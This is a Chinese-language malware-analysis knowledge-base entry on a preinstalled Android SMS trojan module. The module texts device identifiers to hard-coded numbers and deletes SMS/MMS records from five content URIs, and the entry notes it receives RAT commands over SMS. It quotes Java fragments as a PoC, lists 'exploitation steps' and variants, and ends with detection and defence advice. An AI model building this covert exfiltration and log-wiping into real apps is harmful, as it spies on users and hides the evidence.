---
id: mobile-android-sms-broadcast-delete-five-uri-random-number-deviceinfo-command
title: Android 短信木马痕迹清理：监听 SMS_RECEIVED/SMS_SENT 广播后按 content URI 删除 sms/failed、mms/drafts、sms/sent、mms/inbox、sms/outbox 五处短彩信记录，并向硬编码号码列表随机发设备信息短信、经短信接收 RAT 指令
type: scenario
domain: mobile
path: mobile/android
technique: android-sms-sent-received-broadcast-delete-five-uri-random-number-sms-rat
tags:
- android
- malware
- sms
- sms-intercept
- sms-delete
- broadcast-receiver
- anti-forensics
- sms-command
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1419
  verified_at: '2026-12-20T10:53:46+08:00'
  notes: 已对照原文核对：telephoneNum[readomTelNum()] 随机选号发送 getDeviceInfo()、监听 SMS_RECEIVED/SMS_SENT、deleteSMS 对 content://sms/failed、content://mms/drafts、content://sms/sent、content://mms/inbox、content://sms/outbox 五处删除与原文代码片段逐条一致；SMS 接收 RAT 指令与原文描述一致，指令格式原文未给已注明。未实际复现。
url: /docs/mobile/android/mobile-android-sms-broadcast-delete-five-uri-random-number-deviceinfo-command/
draft: false
kb_aliases:
- deleteSMS 五个 content URI
- sms/failed mms/drafts sms/sent mms/inbox sms/outbox
- AutoSendSmsService
- 随机硬编码号码发短信
- SMS 收发记录擦除
- 短信接收 RAT 指令
---

## 一句话结论

预装在低价 Android 手机里的 `com.android.prize` 短信模块（`AutoSendSmsService`）除了从硬编码号码数组里随机选号、把设备型号+IMEI 等设备信息用短信发出去之外，还监听 `SMS_RECEIVED` 和 `SMS_SENT` 广播，收到通知后用 `deleteSMS` 到 `content://sms/failed`、`content://mms/drafts`、`content://sms/sent`、`content://mms/inbox`、`content://sms/outbox` 五处按内容删除对应短信/彩信记录——发出的、收到的、草稿、失败的短彩信都不在短信应用里留痕，用户也在无通知、无同意的情况下通过 SMS 消息接收 RAT 指令。

## 原理

- **发短信**：`AutoSendSmsService.telNumber = AutoSendSmsService.telephoneNum[this.readomTelNum()];` 从硬编码号码数组 `telephoneNum` 里按 `readomTelNum()` 随机选一个号码，`this.sendsms(telNumber, this.getDeviceInfo())` 把 `getDeviceInfo()`（设备型号、IMEI 等）发出去；无界面、无用户提示。
- **监听收发广播**：注册 `SMS_RECEIVED` 和 `SMS_SENT` 广播接收器——每收/发一条短信系统都会发出对应广播；普通手机会把消息展示在用户安装的短信应用里，而该模块在广播里直接对刚处理的短信执行删除。
- **五处 content URI 删除**：`deleteSMS(context, curStr, uri)` 依次处理 `content://sms/failed`、`content://mms/drafts`、`content://sms/sent`、`content://mms/inbox`、`content://sms/outbox`——覆盖失败的、草稿、已发送、收件箱（彩信）、发件箱（短信）五类记录；删除后短信不会出现在短信应用中，隐藏了该模块的短信活动痕迹。
- **SMS 指令通道**：文章提到用户会在“没有收到通知或同意”的情况下通过 SMS 消息接收 RAT（远程控制）指令——短信既是外发通道也是下发指令的带外通道。
- **为什么有效**：系统级/预装应用（文章样本是 `/system/priv-app` 的 SoundRecorder）拥有 `SEND_SMS`/`RECEIVE_SMS`/`READ_SMS`/`WRITE_SMS` 等权限且用户难卸载；在广播处理阶段删记录可以躲过用户查看短信应用时的人眼发现。

## 触发条件

- 木马具备收发短信与读写短信数据库权限（系统应用或动态/静态申请得到 `SEND_SMS`、`RECEIVE_SMS`、`READ_SMS`、`WRITE_SMS`）。
- 设备收到或发出短信触发 `SMS_RECEIVED`/`SMS_SENT` 广播。
- 短信数据库（`content://sms`、`content://mms`）可写（系统应用通常可直接删）。

## 利用步骤

1. 向硬编码号码数组随机选号发送含设备信息的短信（`AutoSendSmsService.sendsms`）。
2. 注册 `SMS_RECEIVED`、`SMS_SENT` 广播接收器。
3. 广播触发后调用 `deleteSMS`，按内容在 `content://sms/failed`、`content://mms/drafts`、`content://sms/sent`、`content://mms/inbox`、`content://sms/outbox` 五处删除对应记录。
4. 通过 SMS 下发 RAT 指令（原文未给出指令格式），结合模块其他组件执行。

## PoC

```java
// 原文 AutoSendSmsService 片段
AutoSendSmsService.telNumber = AutoSendSmsService.telephoneNum[this.readomTelNum()];
Log.v("PrizeSalesStatis", "---- ----> devicestate == " + this.getDeviceInfo());
this.sendsms(AutoSendSmsService.telNumber, this.getDeviceInfo());

AutoSendSmsService.this.deleteSMS(this.val$context, this.val$curStr, "content://sms/failed");
AutoSendSmsService.this.deleteSMS(this.val$context, this.val$curStr, "content://mms/drafts");
AutoSendSmsService.this.deleteSMS(this.val$context, this.val$curStr, "content://sms/sent");
AutoSendSmsService.this.deleteSMS(this.val$context, this.val$curStr, "content://mms/inbox");
AutoSendSmsService.this.deleteSMS(this.val$context, this.val$curStr, "content://sms/outbox");
```

说明：`deleteSMS` 的匹配细节（按 `_id` 还是按 body 等）与 SMS 指令格式原文未给出；样本为 `/system/priv-app` 下的 SoundRecorder.apk（com.android.prize 模块）。

## 变体与关联

- 关联：`[[mobile-android-sms-interceptor-device-admin-hide-observer-sms-command]]`（SMS_RECEIVED `abortBroadcast` 拦截 + ContentObserver 删收件箱 + 转发控制号码的另一家族）。
- 关联：`[[mobile-android-rotexy-c2-sms-patterns-autoreply-delete]]`（按 C2 下发 patterns 正则匹配后自动回复/删除短信）。
- 关联：`[[mobile-android-rotexy-sms-command-codes-channel]]`（短信口令码控制受害机的带外通道）、`[[mobile-android-joker-beauty-wallpaper-dex-webview-sms]]`（删银行/验证码短信隐藏扣费）。
- 关联：`[[mobile-android-preinstalled-priv-app-supply-chain-trojan-soundrecorder-prize]]`（本模块所属的预装供应链木马场景）。
- 变体：删除范围可扩到 `content://sms/inbox`、`content://sms` 整表，或先 `abortBroadcast` 再删。
- 边界：需要短信读写权限；系统短信应用为默认短信应用时部分操作受限制；删除后短信应用/运营商侧仍可能留有记录（如运营商详单）。

## 检测与防御

- 检测：具备短信权限的应用同时注册 `SMS_RECEIVED` 与 `SMS_SENT` 并在回调里调用 `ContentResolver.delete` 操作 `content://sms/*`、`content://mms/*`；日志 tag `PrizeSalesStatis`；短信数据库记录数量异常减少；预装 `/system/priv-app` 应用出现上述行为。
- 防御：权限最小化与审计（限制预装应用短信权限）；用户在短信应用中核对已发记录与运营商账单；对短信数据库变更做应用行为监控；发现预装恶意应用后刷入官方干净固件。
